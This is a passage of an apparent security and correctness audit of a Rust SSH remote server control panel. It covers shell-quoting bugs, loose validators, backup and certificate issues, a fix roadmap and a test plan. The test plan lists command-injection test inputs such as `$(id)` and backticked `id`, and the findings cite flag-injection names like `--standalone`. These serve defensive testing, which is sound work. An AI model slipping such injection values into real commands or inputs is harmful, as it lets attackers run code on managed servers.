**Fix:** read the raw crontab for mutation, preserve every line, and only filter for display. Remove by matching a full line (not `contains`, which can remove unrelated jobs), and skip the write when nothing changed.

### P1-4. nginx and Apache layout assumptions are broken on common distros

- **nginx:** `list_vhosts` returns names from both `sites-available` and `conf.d` ([nginx.rs:9-22](crates/core/src/service/nginx.rs:9)), but `read_vhost`, `write_vhost`, `enable_vhost`, and `disable_vhost` only use `sites-available` ([nginx.rs:24-52](crates/core/src/service/nginx.rs:24)). Selecting a `conf.d` file silently reads/writes the wrong path.
- **Apache:** `base_dir` detects `/etc/httpd` for RHEL, but `list_vhosts`/`read_vhost`/`write_vhost` still use Debian's `sites-available` and `sites-enabled`, and `enable_vhost` calls `a2ensite` ([apache.rs:23-71](crates/core/src/service/apache.rs:23)). Apache on RHEL/CentOS is effectively unsupported despite being detected.
- **PHP:** `list_versions` reads `/etc/opt/remi` on RHEL, but `ini_path` and `restart` assume Debian's `/etc/php/<v>/…` and `php<v>-fpm` ([php.rs:24-26](crates/core/src/service/php.rs:24), [php.rs:79-84](crates/core/src/service/php.rs:79)). RHEL detection leads to broken operations.

**Fix:** model the layout explicitly (enum `VhostLayout { Debian, Rhel }`/`PhpLayout`) and carry the resolved directory with the name. For nginx, return `(name, dir)` or reject `conf.d` names with a clear message. Add `reload` (`nginx -s reload`, `apachectl graceful`) rather than always restarting.

### P1-5. Postfix mailbox passwords are accepted and ignored

[crates/core/src/service/postfix.rs:53-70](crates/core/src/service/postfix.rs:53): the function takes `password`, then does `let _ = password;`. The CLI and GUI both present a password field; the user believes the mailbox has a password. It does not. `doveadm pw` is mentioned in a comment but never invoked.

**Fix:** either implement the password (hash with `doveadm pw -s SHA512-CRYPT` and store in a Dovecot passwd-file or SQL backend) or remove the parameter and UI field until it is implemented. Also `chown -R vmail:vmail` on the whole domain is expensive and rewrites all mailboxes; chown only the new directory.

### P1-6. Dashboard “Restart a service” includes non-services

[dashboard.rs:73-85](crates/gui/src/ui/dashboard.rs:73) iterates `ServiceKind::ALL` and calls `restart_service(session, kind.id())`. That includes `crontab`, `ssl`, `backup`, and `csf`. Those are not systemd units with those names (`csf` runs `lfd`, crontab is `cron`/`crond`, `ssl`/`backup` are not services). Clicking those buttons always fails. `mysql`/`mariadb`, `apache2`/`httpd`, `mongodb`/`mongod` are also distro-dependent.

**Fix:** add a `unit()`/`Option<&'static str>` mapping per `ServiceKind`, return `None` for non-services, and hide those buttons. Reuse the mapping in `restart_service`.

### P1-7. Backup destination bugs

- FTP URL construction does not normalize `dir`: `format!("ftp://{host}:{port}{}/…", dir.trim_end_matches('/'))` ([backup.rs:81](crates/core/src/service/backup.rs:81), [backup.rs:162](crates/core/src/service/backup.rs:162)). Entering `backups` without a leading slash produces `ftp://host:21backups/…` — the port becomes `21backups`.
- The `s3cmd` fallback ([backup.rs:94-104](crates/core/src/service/backup.rs:94), [backup.rs:169-181](crates/core/src/service/backup.rs:169)) does not pass credentials or region. If `aws` is absent and only `s3cmd` is installed, the upload uses whatever ambient config exists (or fails), despite the destination having keys.
- The FTP password is embedded in `curl --user user:pass`, visible in `ps` to every local user on the server. Use `--netrc-file`/`--config` from stdin, or an environment file with `0600`.
- There is no listing, restore, or retention (old backups accumulate forever).

**Fix:** normalize the directory, pass `s3cmd --access_key=… --secret_key=… --host-bucket=…`, move secrets off `argv`, and add list/restore/prune operations.

### P1-7b. Scheduled FTP/S3 backups upload to a file literally named `$ARCHIVE`

In [backup.rs:161-180](crates/core/src/service/backup.rs:161), the generated shell script builds the remote URL/key with `sh_single_quote`:

```rust
let url = format!("ftp://{host}:{port}{}/$ARCHIVE", dir.trim_end_matches('/'));
s.push_str(&format!("curl … -T \"$TMP\" {}\n", sh_single_quote(&url)));
// and for S3:
k = sh_single_quote(&format!("s3://{bucket}/$ARCHIVE"))
```

The result in the script is `'ftp://host:21/dir/$ARCHIVE'` / `'s3://bucket/$ARCHIVE'`. Single quotes suppress expansion, so `$ARCHIVE` is uploaded **literally**; every scheduled run overwrites the same remote object named `$ARCHIVE` instead of using the timestamped archive name. The one-shot `upload` path uses a concrete name and is correct; only `schedule` is affected. The local branch is correct because `$ARCHIVE` sits outside the quoted path ([backup.rs:156-159](crates/core/src/service/backup.rs:156)).

**Fix:** build the URL/key with the variable outside quotes, e.g. `format!("ftp://{host}:{port}{}/\"$ARCHIVE\"", …)` or `format!("s3://{bucket}/") + "\"$ARCHIVE\""`, and quote only the static prefix.

### P1-8. SSL/certbot issues

- `email` is interpolated into the command unquoted and unvalidated ([ssl.rs:55](crates/core/src/service/ssl.rs:55)) — see P0-2.
- `domains` are interpolated as `-d {d}` without quoting ([ssl.rs:53](crates/core/src/service/ssl.rs:53)). `is_safe_domain` allows `*`, and the inner `bash -c` performs pathname expansion on `*.example.com`, so wildcard issuance can expand to unintended names or fail.
- The doc says “issue (or expand)” but there is no `--expand` flag; adding a domain to an existing certificate fails in `--non-interactive` mode.
- `Certificate.domains` is always `vec![name]` ([ssl.rs:32](crates/core/src/service/ssl.rs:32)); it never reads the SANs. The “Domains” column is fake. Expiry is a raw `notAfter=` string with no “days remaining.”
- `list_certificates` does one SSH round trip per certificate, sequentially.
- The certificate directory name comes from remote `ls` and is interpolated unquoted into the `openssl` command ([ssl.rs:24](crates/core/src/service/ssl.rs:24)). A lineage name with shell metacharacters or a wildcard would be expanded/misparsed; quote or validate it.

**Fix:** validate email, quote each `-d`, add `--expand`/`--cert-name`, parse `openssl x509 -noout -ext subjectAltName`, compute days remaining with chrono, and read all certs in one remote loop.

### P1-9. `is_safe_domain` and IP validators are too loose

- `is_safe_domain` ([mod.rs:36-41](crates/core/src/service/mod.rs:36)) accepts labels that start/end with `-`, leading dots, and `*` anywhere. Domain names like `--standalone` pass. Tighten to RFC 1035 labels plus a single leading `*.` wildcard.
- `is_ip` in [hosts.rs:7-11](crates/core/src/service/hosts.rs:7) and [forwarders.rs:10-14](crates/core/src/service/forwarders.rs:10) accepts any mix of hex digits, `.`, and `:`. `abc`, `::::`, and `1.2.3.999` all pass. Use `s.parse::<std::net::IpAddr>()`.
- `is_ip_or_cidr` in [firewall.rs:7-12](crates/core/src/service/firewall.rs:7) has the same issue; use the `ipnet` crate or validate the address and prefix length separately.
- `fail2ban` uses `is_safe_token` for IPs ([fail2ban.rs:38](crates/core/src/service/fail2ban.rs:38), [fail2ban.rs:51](crates/core/src/service/fail2ban.rs:51)), which rejects IPv6 (`:`), so banning an IPv6 address is impossible.
- `hosts`/`forwarders` removal uses the user value as an **unescaped regex** ([hosts.rs:43](crates/core/src/service/hosts.rs:43), [forwarders.rs:42](crates/core/src/service/forwarders.rs:42)). Removing `1.1.1.1` also matches `121x1y1z1`; a hostname with a dot can match unrelated entries.

**Fix:** use typed IP/CIDR parsing; use `grep -F` after splitting fields with `awk`, or escape regex metacharacters; allow IPv6 in Fail2ban.

### P1-10. The GUI output bus is global, not per-host

`Bus.text` / `Bus.errors` are keyed only by action tag ([app.rs:100-115](crates/gui/src/app.rs:100), [app.rs:325-335](crates/gui/src/app.rs:325)). If you list databases on host A, switch to host B, the panel still shows host A's output under “List databases.” The same applies to Docker containers, MySQL users, certificates, and scripts. This can lead to acting on the wrong server.

**Fix:** key results by `(host_key, tag)` or clear the bus on host/screen switch. Also render the host name next to the output.

### P1-11. GUI date formatting and PHP get double-prefix

- `chrono_like` ([meta.rs:160-168](crates/gui/src/ui/meta.rs:160)) prints “days since epoch” plus an HH:MM that is not a real timezone-adjusted clock. A 2026 timestamp shows something like `20766d 03:00`. Use `chrono::DateTime::from_timestamp` and format it.
- `ui_php` “Get setting” prints `format!("{key} = {}", result?)` ([data.rs:371](crates/gui/src/ui/data.rs:371)) while `get_ini` already returns the whole `key = value` line, producing `memory_limit = memory_limit = 128M`. Return just the value from `get_ini`.

### P1-12. Architecture string is inconsistent and wrong on ARM

CLI stores `"32"`/`"64"` ([main.rs:831](crates/cli/src/main.rs:831)); GUI stores `"i386"`/`"x86_64"` ([app.rs:371-375](crates/gui/src/app.rs:371)). On ARM64 the GUI still reports `x86_64`. Store the actual `uname -m` result and use one representation.

### P1-13. `Database`/container/cron identity is ambiguous

`resolve` falls back to matching by display name and returns the first match ([main.rs:1395-1404](crates/cli/src/main.rs:1395)). Two servers can share a name, and `name` is not unique in the schema. The user may connect to the wrong host. Enforce unique names (or disambiguate by key) and report duplicates.

### P1-14. RSA keys use SHA-1 by default

[ssh.rs:62](crates/core/src/ssh.rs:62) calls `PrivateKeyWithHashAlg::new(Arc::new(key), None)`. The russh docs confirm that for RSA, `None` maps to legacy `ssh-rsa` (SHA-1), which modern OpenSSH servers reject by default. RSA key auth will often fail.

**Fix:** negotiate with `handle.best_supported_rsa_hash().await?` and pass `Some(hash)` for RSA.

### P1-15. CSF list reads run unprivileged

[firewall.rs:46-48](crates/core/src/service/firewall.rs:46) uses `session.exec("cat /etc/csf/csf.allow")`, not `sudo`. On typical CSF installs those files are root-only, so “List allowed/denied” returns an empty list. Same pattern for [postfix.rs:12-21](crates/core/src/service/postfix.rs:12) (usually world-readable, but not guaranteed). Use `sudo` for root-owned files and surface permission errors.

---

## 5. P2 — design, UX, and maintainability improvements

### Security/robustness

- **Argument injection:** `is_safe_token` permits a leading `-`, so a container/user/jail name like `-f` becomes a flag. Add `--` before positional names (`docker rm -f -- {name}`, `crontab -u -- {user}`, `pure-pw userdel -- {user}`, `fail2ban-client status -- {jail}`) where supported.
- **Secrets in `argv`:** CLI flags `--password`, `--ftp-password`, `--access-key`, `--secret-key` are visible in shell history and `ps`. Prefer prompts (as `server add` already does), `--password-stdin`, or env/files with `0600`.
- **HTTP catalogs:** `ScriptsClient` accepts `http://` bases ([scripts.rs:91-94](crates/core/src/service/scripts.rs:91)). A MITM can replace a catalog and the GUI can deploy/run it as root. Require HTTPS for remote bases (or an explicit `--insecure`).
- **Unverified downloads:** Roundcube and WP-CLI are fetched and executed/installed as root with no checksum or signature ([installers.rs:41-57](crates/core/src/service/installers.rs:41)). Pin versions and verify a SHA-256/signature.
- **Script catalog trust:** `deploy` ignores `review_status` and has no content preview. Gate deployment on `review_status == "approved"`, show the script/hash, and require confirmation before `run`.
- **`Host`/`Destination` `Debug`:** derived `Debug` prints passwords and keys. Implement redacted `Debug` and avoid `unwrap`/`expect` on user-facing paths (the only remaining ones are the GUI runtime/store constructors, [app.rs:141](crates/gui/src/app.rs:141), [app.rs:150](crates/gui/src/app.rs:150)).
- **`sudo` without a TTY:** RHEL hosts with `Defaults requiretty` will reject the non-PTY `sudo -S` invocation. Consider `-t` or document the requirement; also support `doas`.
- **2FA / agent / jump hosts:** keyboard-interactive auth, ssh-agent, `ProxyJump`, and `~/.ssh/config` are not supported. These are common in real server fleets.
- **No TLS/HTTP timeouts:** `reqwest::Client` is rebuilt per call with no timeout ([scripts.rs:118-127](crates/core/src/service/scripts.rs:118)). Add a shared client with connect/read timeouts.

### Data layer

- Use `uuid::Uuid::new_v4()` instead of the time/PID-derived `uuid_like` ([model.rs:112-121](crates/core/src/model.rs:112)).
- Add schema versioning (`PRAGMA user_version`) and migrations; `CREATE TABLE IF NOT EXISTS` cannot evolve columns.
- Enable WAL and `busy_timeout` so CLI and GUI can share the database without “database is locked” ([store.rs:53-60](crates/core/src/store.rs:53)).
- Add indexes on `logs(server_key, date)` and `config_backups(server_key, service, timestamp)`; add retention/pruning.
- Add foreign keys or delete logs/backups when a host is deleted; currently they are orphaned.
- Make import transactional (`Store::import_hosts`) and validate `ExportBundle.version` ([export.rs:20-25](crates/core/src/export.rs:20)). A malformed/unknown version is silently accepted.
- `row_to_host` silently turns invalid `settings` JSON into `{}` ([store.rs:252](crates/core/src/store.rs:252)); surface a warning instead of dropping data.
- `settings` and `configured_services` are written but never used by any service operation. Either wire them into the service managers (MySQL root credentials, Apache layout, etc.) or remove them from the UI claims.

### Remote execution

- **Session reuse:** most GUI service actions open a new SSH connection, authenticate, run one command, and disconnect. A small connection pool per host (with idle timeout) would make the app dramatically faster and avoid repeated password transmission.
- **Streaming output:** long operations (`apt-get upgrade`, `certbot`, `tar`) are buffered entirely before display. Stream stdout/stderr into the GUI bus and cap history.
- **Output size limit:** `exec` accumulates unbounded `Vec<u8>` ([ssh.rs:104-116](crates/core/src/ssh.rs:104)). Add a limit or spool to a file.
- **Config backup before write:** `Store::insert_config_backup` exists but is unused. Before `write_vhost`/`set_ini`, read the old file, store it, and offer “restore” in the UI. Validate the new config before reloading.
- **Atomic writes:** see P0-7. Also use `install -m 0644` semantics for new files instead of shell redirection (umask-dependent).
- **Large file writes:** `write_file` puts the entire base64 payload in the SSH `exec` command ([exec.rs:88-92](crates/core/src/exec.rs:88)). Multi-megabyte scripts/configs will exceed command-length limits. Stream the payload over the channel.
- **Reload vs restart:** restarting Apache/nginx/PHP on every change drops connections. Add `reload`/`graceful`.
- **Idempotency:** `postfix::add_domain`/`add_mailbox` append duplicates; only some `hosts`/`forwarders` operations dedupe. Make all “add” operations idempotent or report duplicates.

### UX/safety

- **Confirm destructive actions:** Drop database, delete server, remove container, purge cache, apply updates, and overwrite vhost all execute on a single click. Add a confirmation modal (ideally typing the object name for drops/deletes).
- **Password edit semantics:** editing a server pre-fills the stored password; clearing the field silently deletes it ([inputs.rs:68-82](crates/gui/src/inputs.rs:68), [inputs.rs:116-121](crates/gui/src/inputs.rs:116)). Use a “leave blank to keep current” placeholder.
- **In-memory fallback:** if the database cannot be opened, the GUI silently switches to an in-memory DB ([app.rs:138-145](crates/gui/src/app.rs:138)) and shows the error as a non-error notice ([app.rs:164](crates/gui/src/app.rs:164)). Users can add servers and lose them on exit. Show a blocking error instead.
- **Scripts screen requires a host:** `Screen::needs_host` returns true for Scripts ([app.rs:72-74](crates/gui/src/app.rs:72)), but browsing the catalog does not need one. Minor, but it blocks the catalog when no server is selected.
- **Persist UI state:** theme, selected server, and last screen are lost on restart. `eframe::Storage` can persist them.
- **Connection status:** `Test` and failed operations never update `host.status` to offline. Show reachability and last-checked time.
- **Logs screen:** after P1-1, also add filtering, pagination, response detail, and stable timestamps.
- **Command history:** the Logs table currently stores commands only; if implemented, store a redacted command, exit code, duration, and truncated output.

### Feature gaps vs. the original control-panel feature set (if parity is the goal)

- No service installation/configuration wizard (Apache/nginx/PHP/MySQL/Postfix), despite the doc comments referencing the original panel's installers. Only phpMyAdmin, Roundcube, and WP-CLI are installable.
- No DNS zone management, no mail DKIM/SPF, no mailbox deletion, no FTP directory management.
- Backups have no list/restore/retention.
- SSL has no certificate detail view, revocation, DNS-01/wildcard flow, or auto-renew scheduling.
- Firewall only supports CSF; no ufw/firewalld/nftables.
- Fail2ban has no “recent attacks” view despite the doc comment.
- No service status/health dashboard, no metrics/graphs, no notification/alerts.
- No multi-user/roles (it is a single-user local tool, which is fine — document that).

---

## 6. Repo, build, and documentation

- No `README.md`, no `LICENSE` file (Cargo declares MIT), no root `.gitignore`.
- The workspace root is not a git repository, but `crates/cli/.git` and `crates/core/.git` exist as nested empty repos. This makes version control confusing. Remove the nested `.git` directories and initialize one repo at the root.
- `crates/core/target` is ~919 MB and `target` is ~5.1 GB. Delete the nested target and add `/target`, `/dist`, `.DS_Store` to `.gitignore`.
- `crates/core/Cargo.toml` depends on `anyhow`, but core never uses it; remove it. Consider `uuid`, `ipnet`, and `tracing` additions.
- Pin an MSRV (`rust-version`) — edition 2024 requires Rust 1.85+, and the code uses `let ... &&` chains, which need Rust 1.88+. Document it.
- Add CI: `cargo fmt --check`, `cargo clippy -- -D warnings`, `cargo test`, `cargo deny check`, and a macOS GUI build.
- Add `#![deny(unsafe_code)]` to the crates (there is no unsafe today).
- `scripts/bundle-macos.sh` assumes a release binary exists; add `cargo build --release` or a clear precondition. Add an app icon and consider Developer ID signing/notarization for distribution.
- The `.remotepanel` bundle format is custom (`{version, hosts}`); the GUI claims it is “the same shape as the original panel.” Verify against a real the original panel export, or soften the claim. Likewise, `/etc/remotepanel.conf` rendering is not verified against the original panel's actual format.

---

## 7. Suggested fix order

### Phase 1 — make it safe (1–3 days)

1. **Fix `CommandBuilder::wrap`** (single-quote the inner script or use stdin transport) and add regression tests. This also fixes MongoDB.
2. **Validate every interpolated value** from P0-2; quote everything else. Add tests for each validator.
3. **Secure the store/export**: `0700` dir, `0600` files, redacted `Debug`, redact `settings`.
4. **Add `sudo_password`** and `sudo -n` probing; stop requiring the SSH password for key auth.
5. **Add connect/command timeouts and always send EOF**; cap output.
6. **Replace `/tmp` fixed paths** with `mktemp` + `umask 077` + cleanup; make config writes atomic.
7. **Verify host keys** (TOFU + known-hosts/fingerprint), and fix RSA hash negotiation.

### Phase 2 — correctness (3–5 days)

8. Wire the **audit log** and **config backups**; redact secrets; add retention/indexes.
9. Fix **error swallowing** (`2>&1`, exit codes, `read_file` missing file, nginx `-t`).
10. Preserve **crontab** comments and make add/remove line-accurate.
11. Fix **Apache/nginx/PHP layout** handling; add reload; fix dashboard service mapping.
12. Fix **Postfix password** (implement or remove), backup FTP/S3 issues, SSL quoting/`--expand`/SANs, IP validation/regex, IPv6.
13. Fix **GUI stale results**, date formatting, PHP double-prefix, ARM arch, in-memory fallback, password-edit semantics.

### Phase 3 — polish/parity (1–2 weeks)

14. Session pooling, streaming output, cancel buttons.
15. Confirmation dialogs and destructive-action safeguards.
16. README/architecture/security docs, LICENSE, CI, MSRV, packaging.
17. Feature-gap work (installers, SSL details, backup restore, firewall backends) as product priorities dictate.

---

## 8. Test plan

- **Transport:** a test that runs the generated `sudo …` command through `sh -c` with `sudo` replaced by a capture program and asserts payloads such as `$(id)`, `` `id` ``, `"`, `'`, `\`, and `$S` are not expanded in the outer shell.
- **Validators:** table tests for `is_safe_token`, `is_safe_domain` (including `--standalone`, `*.example.com`, leading/trailing `-`), `is_safe_path` (spaces, `..`, `$`), email, charset, cron schedule, IP/CIDR, and PHP keys with dots.
- **Command builders:** extract pure command-building functions and golden-test them for vhosts, php.ini, MySQL/Postgres SQL, SSL, FTP, backups, and cron.
- **Store:** permissions test (Unix), migration test, concurrent CLI+GUI access (WAL), import transaction/rollback, log retention.
- **Files:** `read_file` on a missing file returns `NotFound`; `decode_base64_block` rejects garbage; `write_file` is atomic and preserves permissions.
- **Crontab:** add/remove preserves comments, `MAILTO`, blank lines, and trailing newline.
- **SSH integration:** run a `russh` test server (or a disposable Linux VM/container) to test password/key auth, timeouts, EOF, sudo, and error propagation.
- **Mock service commands:** a fake `SshSession` trait would make most service modules unit-testable without a host. Consider introducing `trait RemoteExec` and implementing it for `SshSession` and a test double.
- **Fuzzing/property tests:** sanitizers and command builders are good candidates for `proptest`/`cargo-fuzz`.
- **CI:** `cargo fmt --check`, `clippy -D warnings`, `test`, `audit`, `deny`, plus a headless GUI compile check.

---

## 9. What is already good

- Clear crate split: core has no UI dependencies, CLI and GUI are thin consumers.
- Consistent `Result`/`Error` design and `?` propagation; no `unsafe`.
- Parameterized SQL everywhere, so the local database is not SQL-injectable.
- The base64 file-transport idea is sound; it just needs quoting and error handling.
- A meaningful set of validators and a `sh_single_quote` helper — the right idea, undermined only by the wrap bug.
- Async service APIs with `&mut SshSession` are easy to follow; the GUI message-bus pattern keeps the UI responsive.
- Existing unit tests for exec, store, export, and scripts; clippy-clean codebase.
- The feature map is broad for a 7.5k-line codebase, and the the original panel mirroring is documented in module comments.

---

## 10. Reference: key files

| Concern | File |
|---|---|
| Command construction/escaping | [crates/core/src/exec.rs](crates/core/src/exec.rs) |
| SSH/sudo/auth | [crates/core/src/ssh.rs](crates/core/src/ssh.rs) |
| SSH config import | [crates/core/src/ssh_config.rs](crates/core/src/ssh_config.rs) |
| Live SSH integration test | [crates/core/tests/ssh_live.rs](crates/core/tests/ssh_live.rs) |
| SQLite store/schema | [crates/core/src/store.rs](crates/core/src/store.rs) |
| Host/log/backup models | [crates/core/src/model.rs](crates/core/src/model.rs) |
| Validators | [crates/core/src/service/mod.rs](crates/core/src/service/mod.rs) |
| Backup engine | [crates/core/src/service/backup.rs](crates/core/src/service/backup.rs) |
| Cron | [crates/core/src/service/crontab.rs](crates/core/src/service/crontab.rs) |
| Web servers | [crates/core/src/service/apache.rs](crates/core/src/service/apache.rs), [nginx.rs](crates/core/src/service/nginx.rs) |
| Databases | [mysql.rs](crates/core/src/service/mysql.rs), [postgresql.rs](crates/core/src/service/postgresql.rs), [mongodb.rs](crates/core/src/service/mongodb.rs) |
| PHP/mail/FTP | [php.rs](crates/core/src/service/php.rs), [postfix.rs](crates/core/src/service/postfix.rs), [pureftpd.rs](crates/core/src/service/pureftpd.rs) |
| Security services | [firewall.rs](crates/core/src/service/firewall.rs), [fail2ban.rs](crates/core/src/service/fail2ban.rs), [ssl.rs](crates/core/src/service/ssl.rs) |
| Scripts/installers | [scripts.rs](crates/core/src/service/scripts.rs), [installers.rs](crates/core/src/service/installers.rs) |
| Import/export | [crates/core/src/export.rs](crates/core/src/export.rs) |
| CLI commands | [crates/cli/src/main.rs](crates/cli/src/main.rs) |
| GUI state/bus | [crates/gui/src/app.rs](crates/gui/src/app.rs) |
| GUI screens | [crates/gui/src/ui/](crates/gui/src/ui/) |
